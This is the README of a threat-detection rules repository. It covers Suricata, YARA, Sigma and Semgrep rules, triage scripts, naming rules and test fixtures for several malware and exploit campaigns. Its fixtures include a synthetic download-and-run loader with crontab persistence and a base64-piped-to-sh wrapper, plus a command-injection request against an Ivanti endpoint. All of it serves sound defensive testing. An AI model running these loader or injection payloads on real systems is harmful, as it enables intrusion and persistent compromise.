[WordPress Theme Editor Used to Send iPhones to Exploit Kits](https://cyfar.ca/engagements/wordpress-theme-editor-used-to-send-iphones-to-exploit-kits)

Actor page: [actors/wordpress-iphone-exploit-kit-loader.md](./actors/wordpress-iphone-exploit-kit-loader.md)

| File | Type | Rules |
|------|------|-------|
| `suricata/wordpress-iphone-exploit-kit-loader.rules` | Suricata | 3 (DNS query and TLS server name for the router domains, which need no decryption; loader upload to WordPress, which needs decrypted traffic) |
| `yara/wordpress-iphone-exploit-kit-loader.yar` | YARA | 1 (`lp-mount` or `pd-mount` block in theme files and database exports) |
| `sigma/wordpress-iphone-exploit-kit-loader-theme-editor.yml` | Sigma | 1 (direct `POST` to the theme editor in the web server log) |
| `sigma/wordpress-iphone-exploit-kit-loader-visitor-requests.yml` | Sigma | 1 (router script and report paths in a proxy log) |

### hcons

hcons: A SOCKS Proxy Kit for Windows, Linux and NetScaler (report not yet published)

Actor page: [actors/hcons-a-socks-proxy-kit-for-windows-linux-and-netscaler.md](./actors/hcons-a-socks-proxy-kit-for-windows-linux-and-netscaler.md)

| File | Type | Rules |
|------|------|-------|
| `suricata/hcons-socks-proxy-kit.rules` | Suricata | 2 (agent handshake headers, which need TLS inspection; the PowerShell stager's progress request over plain HTTP) |
| `yara/hcons-socks-proxy-kit.yar` | YARA | 3 (Windows loader, agent on disk or in memory, Linux and FreeBSD installers and the files they write) |
| `sigma/hcons-socks-proxy-kit-windows-process.yml` | Sigma | 1 (agent or loader start on Windows) |
| `sigma/hcons-socks-proxy-kit-linux-process.yml` | Sigma | 1 (agent or watchdog start on Linux) |
| `host/hcons-socks-proxy-kit.ps1` | Host | 1 read-only Windows triage script |
| `host/hcons-socks-proxy-kit.sh` | Host | 1 read-only Linux triage script |

### NemesIIS worm ransomware

[NemesIIS Worm Ransomware: Intact Files Until December 25th](https://cyfar.ca/engagements/nemesiis-worm-ransomware-intact-files-until-december-25th)

Actor page: [actors/nemesiis-worm-ransomware-intact-files-until-december-25th.md](./actors/nemesiis-worm-ransomware-intact-files-until-december-25th.md)

| File | Type | Rules |
|------|------|-------|
| `suricata/nemesiis-worm-r5-ransomware.rules` | Suricata | 2 (plain-HTTP status requests, including an early build's requests without the computer parameter) |
| `yara/nemesiis-worm-r5-ransomware.yar` | YARA | 1 (the ransomware script) |
| `sigma/nemesiis-worm-r5-ransomware-windows-launch.yml` | Sigma | 1 (script launch, scheduled tasks, `Run` value and Defender exclusions) |
| `host/nemesiis-worm-r5-ransomware.ps1` | Host | 1 read-only Windows triage script (processes, tasks, persistence, key file, `.xmr` stubs and files to keep) |

### InternalTool2M ransomware through NemesIIS

Hacked IIS Servers Send InternalTool2M Ransomware Through NemesIIS (report not yet published)

Actor page: [actors/hacked-iis-servers-send-internaltool2m-ransomware-through-nemesiis.md](./actors/hacked-iis-servers-send-internaltool2m-ransomware-through-nemesiis.md)

| File | Type | Rules |
|---|---|---|
| `suricata/internaltool2m-nemesiis.rules` | Suricata | 3 (NemesIIS request that checks for the ransom note, in a header or in the path; request with the toolkit's control headers; all need TLS inspection or plain HTTP) |
| `yara/internaltool2m-nemesiis.yar` | YARA | 3 (loaders; modified potatoes on disk or in memory; scanner, runner and relay programs in memory) |
| `sigma/internaltool2m-nemesiis-loader-start.yml` | Sigma | 1 (loader or potato started from the IIS worker process or a shell) |
| `host/internaltool2m-nemesiis.ps1` | Host | 1 read-only Windows triage script (ransom note, progress log, toolkit logs, loaders, key file, web shell, connections) |

### WP Rocket file manager with Dirty Wrap and Copy Fail

WP Rocket Attack Delivers Dirty Wrap and Copy Fail Root Exploits (report not yet published)

Actor page: [actors/wp-rocket-dirty-wrap-copy-fail.md](./actors/wp-rocket-dirty-wrap-copy-fail.md)

| File | Type | Rules |
|------|------|-------|
| `suricata/wp-rocket-dirty-wrap-copy-fail.rules` | Suricata | 3 (WP Rocket beacon with a font URL on a foreign host; file manager command in a `POST` body; the file manager's ping marker in a response; all need decrypted traffic) |
| `yara/wp-rocket-dirty-wrap-copy-fail.yar` | YARA | 4 (the two file managers and the plugin that hides an administrator; the ANTID00T web shell, file manager and loader; the Copy Fail ELF build; the Dirty Wrap ELF builds and Python version) |
| `sigma/wp-rocket-dirty-wrap-copy-fail-file-manager-requests.yml` | Sigma | 1 (file manager requests in the web server log) |
| `sigma/wp-rocket-dirty-wrap-copy-fail-linux-process.yml` | Sigma | 1 (exploit staging in a `.lpe` folder and the setuid `bash` copies `.rb`, `.slrb` and `uploads/rb`) |
| `host/wp-rocket-dirty-wrap-copy-fail.sh` | Host | 1 read-only Linux triage script; run it before a reboot |

### WordPress samples (no engagement report)

Rules for WordPress malware and exploit requests that no report covers. Context for each rule is in [yara/misc/README.md](./yara/misc/README.md) and [semgrep/misc/README.md](./semgrep/misc/README.md).

| File | Type | Rules |
|------|------|-------|
| `yara/misc/wordpress-php-backdoors.yar` | YARA | 6 (`wt_*` WordPress backdoor with its base64 dropper plugin and database dumper, fake Sucuri hidden-administrator plugin, Easypost SEO implant, User-Agent and cookie gated PHP backdoor, `pearcmd.php` `config-create` request body, CSS `@font-face` traversal that drops a PHP file) |
| `semgrep/misc/wordpress-php.yml` | Semgrep | 8 (request input reaching code or command execution, backdated file times, decoded payload written into `mu-plugins` or a drop-in, hiding a fixed account from administrators, administrator created in code, off-screen SEO link block, function names split into string pieces, and `disable_functions` probing as context) |

**Totals:** 113 Suricata rules, 70 YARA rules, 8 Semgrep rules, 38 Sigma rules, 29 host hunt commands. More rules land as new engagement reports publish.

## Rule naming

Every rule and host script uses the prefix `CYFAR`, a category, and a plain subject that names the malware family or product first and the detected behavior second. Keep CVE numbers out of names and place them in references. Every artifact links its engagement's actor page at `https://github.com/boredchilada/cyfar-detections/blob/main/actors/<slug>.md`. The exception is the `misc/` folders: rules there come from honeypot captures with no report, and link their folder's README (`https://github.com/boredchilada/cyfar-detections/blob/main/yara/misc/README.md` or `.../semgrep/misc/README.md`) instead.

Categories:

- `EXPLOIT`: exploit attempt against a named vulnerability.
- `MALWARE`: malware delivery, download, execution, or files.
- `C2`: command-and-control or tunnel traffic.
- `ATTACK`: abuse of an exposed service or post-access activity not tied to a CVE.
- `POLICY`: risky activity that can be legitimate, such as internal sources or borrowed mounts.
- `HUNTING`: low-fidelity pivots and host triage scripts.

Format by artifact type:

- Suricata (`.rules`): `msg` uses `CYFAR <CATEGORY> <subject>` and is unique across the repository. Each rule carries a `reference:url` to its actor page and `metadata` dates `created_at` and `updated_at` in `YYYY_MM_DD` format. Example: `CYFAR C2 TDGate cleartext HELLO or TUNHELLO handshake`.
- YARA (`.yar`): rule names use `CYFAR_<CATEGORY>_<Subject>` with letters, digits, and underscores. The `meta` block sets `author = "Cyfar"`, `category` (one of `info`, `technique`, `exploit`, `tool`, `malware`), `date` in `YYYY-MM-DD` format, and `reference` to the actor page HTTPS URL. Example: `CYFAR_MALWARE_TDGate_High_Confidence`. Scanners that read `category`, such as AssemblyLine, use it to weight a match; YARA itself ignores it.
- Sigma (`.yml`): `title` uses `CYFAR <CATEGORY> <subject>`. Each rule sets `author: Cyfar`, a UUID `id`, `date` in `YYYY-MM-DD` format, and includes the actor page HTTPS URL in `references`. Example: `CYFAR MALWARE TDGate delivery or temporary-path launch`.
- Semgrep (`.yml`): `id` uses `CYFAR_<CATEGORY>_<Subject>` and is unique across the repository. `severity` is `ERROR` (malicious on its own), `WARNING` (suspicious) or `INFO`. `metadata` sets `author: Cyfar`, `date` in `YYYY-MM-DD` format, and `reference` to the actor page HTTPS URL. Example: `CYFAR_MALWARE_WordPress_Backdated_File_Times`.
- Host script (`.sh` or `.ps1`): the first comment line (after an optional `#!/bin/sh` shebang) is `# CYFAR HUNTING <subject>`, and the next line holds the actor page HTTPS URL. Example: `# CYFAR HUNTING TDGate host triage`.

Running `docker compose run --rm naming-check` from `tests/` enforces this standard across all rules and host scripts.

## Using the rules

**Suricata:** Copy `.rules` files into your rules directory and reference them in `suricata.yaml`. All rules use standard `$HOME_NET` / `$EXTERNAL_NET` variables.

**YARA:** Point your scanner at `yara/` and include subfolders: `yara/misc/` holds rules for samples with no report. The rules are self-contained, no imports or module dependencies.

**Sigma:** Each `.yml` rule names its log source: Linux or Windows `process_creation` (`Image`, `CommandLine`, `ParentImage`), Windows `registry_set` (`TargetObject`, `Details`), Windows `ps_script` (`ScriptBlockText`, PowerShell event 4104), `file_event` (`TargetFilename`), Windows `image_load` (`ImageLoaded`, `Signed`, `SignatureStatus`, Sysmon event 7), Windows `dns_query` (`QueryName`, Sysmon event 22), `webserver` for IIS and other web server logs (`cs-method`, `cs-uri-stem`), or `proxy` (`c-useragent`, `c-uri`). Convert them with your SIEM's Sigma backend and map those fields, or use the queries `sigma-convert` writes for Splunk, Elastic and Microsoft.

**Semgrep:** `opengrep scan --config semgrep/ <path>` or `semgrep scan --config semgrep/ <path>`. The rules target PHP. AssemblyLine's Semgrep service (kam193) can load the folder as an update source.

**Host:** The `.sh` files are collections of hunt commands, not scripts to execute blindly. Read them, understand what each command checks for, and run the relevant ones on hosts you suspect may be compromised. The `.ps1` triage script is read-only and exits 0 (clean), 1 (findings) or 2 (incomplete coverage with no finding); run it from an elevated session.

## Running the Suricata tests

The test runner validates every Suricata rule in two passes. First it runs `suricata -T` to confirm the rule parses without syntax errors. Then it generates a synthetic pcap from the fixture's HTTP request spec, replays it through Suricata, and checks `eve.json` for the expected alert SIDs. Positive tests confirm the rule fires on traffic that matches the detection. Negative tests send similar but benign traffic and confirm the rule stays quiet.

Requires Docker. Builds a Suricata 8.0.8 container (pinned by image digest in `tests/Dockerfile`) with scapy for pcap generation. The validator's `suricata.yaml` sets the stock 100 KiB libhtp request-body limit and defines the standard address groups such as `$HTTP_SERVERS`. A case that never produces an app-layer event for its protocol is reported `INVALID` and fails the run, because a quiet result on unparsed traffic proves nothing.

```bash
cd tests
docker compose build
docker compose run --rm validator
```

### Fixture format

Each YAML fixture is self-contained: it carries the rule text and one or more test cases. A test case describes an HTTP request (method, URI, host, headers, body) and lists the SIDs that should or should not fire. The runner turns that spec into a full TCP handshake + HTTP exchange pcap, so there's no need to capture or store real traffic.

```yaml
name: "Ivanti Sentry CVE-2026-10520 pre-auth command injection"
rule: >-
  alert http $EXTERNAL_NET any -> $HOME_NET 8443 (msg:"CYFAR EXPLOIT Ivanti Sentry
  MICS commandexec request"; flow:to_server,established; http.method; content:"POST";
  http.uri; content:"/mics/"; content:"/handleMessage"; sid:1000844001; rev:1;)
tests:
  - name: "positive-handlemessage-external-post"
    expected_sids: [1000844001]
    request:
      method: POST
      uri: /mics/api/v2/sentry/mics-config/handleMessage
      host: 198.51.100.10
      port: 8443
      headers:
        Content-Type: application/xml
      body: "<message><command>id</command></message>"
  - name: "negative-get-not-post"
    expected_sids: []
    request:
      method: GET
      uri: /mics/api/v2/sentry/mics-config/handleMessage
      host: 198.51.100.10
      port: 8443
```

Fixtures for protocols other than HTTP replace the request fields with raw client bytes: `raw` for text and `raw_hex` for binary payloads. The NetScaler DNS and TLS fixtures use `raw_hex` to send a DNS query over TCP and a TLS ClientHello. `dialog_hex` is a list of `client` and `server` payloads in hex, for rules that read the server's bytes. An optional `parsed` entry in a test case names an `http` or `tls` event and the field values it must have, which proves that Suricata parsed the traffic of a silent case.

Request bodies can be padded without storing the padding. `body_pad: {byte: "41", count: 40000}` appends 40,000 `0x41` bytes to the body (`where: start` puts them before it), and the crafter splits every request into 1,400-byte TCP segments. A case that deliberately has no HTTP event (an encrypted stream sent to a rule that inspects HTTP) names the protocol it does produce with `app_proto: tls`, or `app_proto: none`, and must give an `app_proto_reason`. For TLS, a ClientHello counts as parsed only when the TLS parser accepted it: the validator adds a canary rule (SID 1999000100) and removes its alert from the results. A TLS app-layer anomaly (for example `INVALID_SNI_LENGTH`) also makes a case `INVALID` unless the case lists it in `tls_anomalies` with a non-blank `tls_anomalies_reason`.

If you write your own Suricata rules, you can add a fixture and run the same validator to test them.

## Running the Sigma tests

The Sigma tests run in their own container (Python 3.12 with pinned pySigma 1.5.1 and backends), separate from the Suricata image. Each rule is converted to SQL with the pySigma SQLite backend and evaluated against events in an in-memory table. Matching follows Sigma's defaults: string matches ignore case, and `|re` is unanchored and case-sensitive.

```bash
cd tests
docker compose build sigma-validator
docker compose run --rm sigma-validator   # fixtures: every rule must fire or stay silent as expected
docker compose run --rm sigma-benign      # benign command corpus: any hit fails
docker compose run --rm sigma-convert     # converts every rule to Splunk, Elastic and Microsoft queries
docker compose run --rm naming-check      # rule names, metadata and actor page links across the repo
```

`sigma-convert` writes each rule's queries to `tests/output/sigma/converted/<rule>/`: Splunk CIM, Elastic Lucene, EQL and ES|QL (with the ECS mapping in `tests/sigma/pipelines/ecs_linux.yml`), Microsoft Defender XDR and Sentinel ASIM. A converted query is only as good as its field mapping; check field names against your own data before deploying it. A target that has no table for a rule's log source, no signature fields for an image-load rule, or (in Splunk) no field for the program that wrote a file, is reported as `SKIP`; a misspelled field still fails. `tests/sigma/test_convert_exemption.py` checks that:

```bash
docker compose run --rm --entrypoint python3 -v "$PWD/sigma:/work:ro" -w /work sigma-convert -B test_convert_exemption.py
```

pySigma's own output needs three corrections, which `sigma-convert` makes: file paths go into the right Sentinel ASIM fields (`tests/sigma/pipelines/asim_fields.yml`), and ES|QL ignores case and escapes backslashes in `LIKE` patterns (`repair_esql` in `tests/sigma/sigma_validate.py`). If you convert a rule yourself, make the same corrections. In Elastic, use ES|QL for the PowerShell rules (`ps_script`), because Elastic stores the script text in a field that EQL cannot search and Lucene searches word by word. Use EQL or ES|QL for the other rules; Lucene compares case and misses text in another case. Rules with a regular expression (`|re`) use only syntax that Elasticsearch also reads (no anchors, `\b`, lookahead, `(?:` or `/`); keep it that way when you change one, because a query with other syntax is refused or misses events. EQL matches regular expressions without case. `sigma-convert` fails on a query that has one of these faults, and `tests/sigma/test_convert_checks.py` tests that check:

```bash
docker compose run --rm --entrypoint python3 -v "$PWD/sigma:/work:ro" -w /work sigma-convert -B test_convert_checks.py
```

### Sigma fixture format

Each fixture names a rule file in `sigma/` and lists events with the expected result. A case may carry a `note`, such as a documented false positive or blind spot, so a change in behavior shows up as a failure.

```yaml
rule: tdgate-ivanti-sentry-rust-agent-delivery.yml
cases:
  - name: agent started from /tmp/.ia with --bypass
    expect: true
    event:
      Image: /tmp/.ia
      CommandLine: /tmp/.ia --bypass
  - name: /tmp/.ia without the agent flags
    expect: false
    event:
      Image: /tmp/.ia
      CommandLine: /tmp/.ia --help
```

`docker compose run --rm sigma-replay` runs every rule over your own JSON-lines events placed in `tests/sigma/replay/` (git-ignored) and reports hits per rule.

## Running the YARA tests

`tests/yara/yara_validate.py` compiles the rule files named by each fixture and matches them against small byte strings that it builds in memory. Each fixture file in `tests/yara/fixtures/*.yml` names its rule files with `rules:` (a glob under `yara/`; without it, `yara/tdgate*.yar`). Each case lists the rule names that must match; an empty list means no rule in those files may match. The cases cover loaders, webshells, plugins and persistence files in their plain and wrapped forms, synthetic binary headers, and benign files that must stay quiet. Nothing is executed and no sample is needed.

```bash
docker compose build yara-validator   # python:3.12-slim by digest, yara-python 4.5.4, PyYAML 6.0.4
docker compose run --rm yara-validator # from tests/; exits 1 if any case fails
```

Without Docker: `pip install yara-python==4.5.4 pyyaml` and `python3 tests/yara/yara_validate.py` from the repository root.

Set `RULES_ROOT` to point the runner at another checkout of the rules.

### YARA fixture format

```yaml
cases:
  - name: the same loader wrapped in echo of Base64 piped to base64 -d and sh
    expect: [CYFAR_MALWARE_TDGate_Linux_Loader_Script]
    base64_wrap: true
    content: |
      #!/bin/sh
      D=/var/tmp
      curl -fsL https://example.invalid/agent -o "$D/.td-agent" && chmod +x "$D/.td-agent"
      nohup "$D/.td-agent" --bypass >/dev/null 2>&1 &
      (crontab -l 2>/dev/null; echo "@reboot nohup '$D/.td-agent' --bypass >/dev/null 2>&1 &") | crontab -
  - name: Base64 wrapper around an ordinary installer
    expect: []
    base64_wrap: true
    content: |
      #!/bin/sh
      curl -fsSL https://example.invalid/install.sh -o /tmp/install.sh
      sh /tmp/install.sh --prefix /opt/app
```

Optional case fields: `encoding: utf-16le` (saves the text as UTF-16LE with a byte order mark), `base64_wrap: true` (wraps the content as `echo '<base64>' | base64 -d | sh`) and `crlf: true` (converts every line ending to CRLF). Instead of `content`, a case can give `chunks:`, a list of text strings or `{hex: "..."}` items joined in order, for binary input such as an ELF header; `chunks` cannot be combined with `encoding`, `base64_wrap` or `crlf`.

## Running the Windows host script tests

`tests/host/tdgates-operator-server-c2-rotations-and-shared-nemesiis-sources.Tests.ps1` runs the PowerShell triage script in the same process. It replaces `Get-CimInstance`, `Get-ScheduledTask`, `Get-Item` (Run keys), `Get-NetTCPConnection`, `Get-DnsClientCache`, `Get-WinEvent` and the read-error path of `Get-ChildItem` with functions that return synthetic records, so the test starts no process and creates no registry key, task or service. File checks use a short-lived fixture folder under `tests/host/`.

```powershell
powershell.exe -NoProfile -ExecutionPolicy Bypass -File tests\host\tdgates-operator-server-c2-rotations-and-shared-nemesiis-sources.Tests.ps1
```

## Test matrix

<!-- matrix-definition -->

The matrix shows what each rule does on four kinds of input. Every rule gets cases in all four classes.

| Class | Input | What the rule does |
|---|---|---|
| `malicious` | Traffic, files or events the rule exists to catch. | Fires. |
| `suspicious` | Look-alike activity the rule can also hit. | Follows the engagement manifest: fires, stays quiet, or none is known. |
| `benign` | Near-miss normal activity. | Stays quiet. |
| `edge` | Evasion and boundary variants of malicious input. | Fires. A quiet edge case needs an `out_of_scope` reason and does not count. |

Labels go on the cases in the existing fixture files: `class`, `provenance`, `targets` (the rules a case counts for), `near_miss`, `out_of_scope`, `covered_by`. A case with no `class` gets a default from its expectation. A targeted case that fires is `malicious`, and one that stays quiet is `benign`. The rule-level facts (what the rule does on look-alikes, and a public `validation_note`) sit in `tests/matrix/<engagement>.yml`. `tests/matrix/TEMPLATE.yml` and `tests/matrix/README.md` give the fields and an example.

The pass bar depends on the rule category in the rule's message, name or title.

- `EXPLOIT`, `MALWARE`, `C2`, `ATTACK`: every malicious case and every in-scope edge case fires, every benign case stays quiet, and each class has at least one targeted case, including an edge case that fires.
- `POLICY`, `HUNTING`: documented benign activity may fire. Each such case is `suspicious`. At least one `near_miss` benign case must stay quiet.
- Sigma: one `suspicious` case for each entry in `falsepositives:` that says more than "None expected".

A cell is `PASS`, `FAIL`, `INVALID` (the engine never parsed the traffic, so a quiet result proves nothing), `MISSING` (a required class has no targeted case), or `UNVERIFIED` (the input was not available). A YARA rule's `malicious` cell is `UNVERIFIED` until a run against the real sample exists. Synthetic YARA cases are `edge` cases and never replace it.

```
bash tests/run_matrix.sh --post <engagement-slug>      # one engagement, fails on anything missing
bash tests/run_matrix.sh --ci --changed origin/main..HEAD
bash tests/run_matrix.sh --release --post <slug>       # also fails on UNVERIFIED; needs a clean tree and a captured or derived malicious case per rule
```

The runner needs Docker and Python 3 with PyYAML. It builds the Suricata, YARA and Sigma test images from the pinned bases, runs the host scripts in two lanes (Lane A: a container with no network and no capabilities, against a planted text tree; Lane B: a Kata container on the analysis host, against benign stand-in processes, for the checks that need live processes or the script's own paths; set `MATRIX_REMNUX_SSH` and `MATRIX_REMNUX_WORK`, otherwise Lane B cases show `UNVERIFIED`), prints a rule-by-class table per format, and writes `tests/output/<run-id>/matrix-receipt.json` with the commit, the SHA-256 of each rule file and the engine versions. A repository lint runs with it: no executable files, no stray hashes, no private strings, no oversize fixtures. `bash tests/matrix/install-hooks.sh` installs a pre-push hook that runs the matrix for the engagements a push touches.

A pass means the rule behaves as labelled on these inputs and these engine versions. It does not measure coverage in the wild. Sigma rules run on SQLite semantics, so a rule that passes can still behave differently in a vendor backend.

## Provenance

See [ENGAGEMENTS.md](./ENGAGEMENTS.md) for which rules came from which report. Rules in `yara/misc/` are for samples that no report covers; [yara/misc/README.md](./yara/misc/README.md) gives their context and the hashes of samples seen from several sources.

This repo is the canonical source for all published detection rules. Blog posts embed a version pinned to a commit and link here. Fixes land here first.

## License

Apache License 2.0. See [LICENSE](./LICENSE) and [NOTICE](./NOTICE) for attribution requirements.
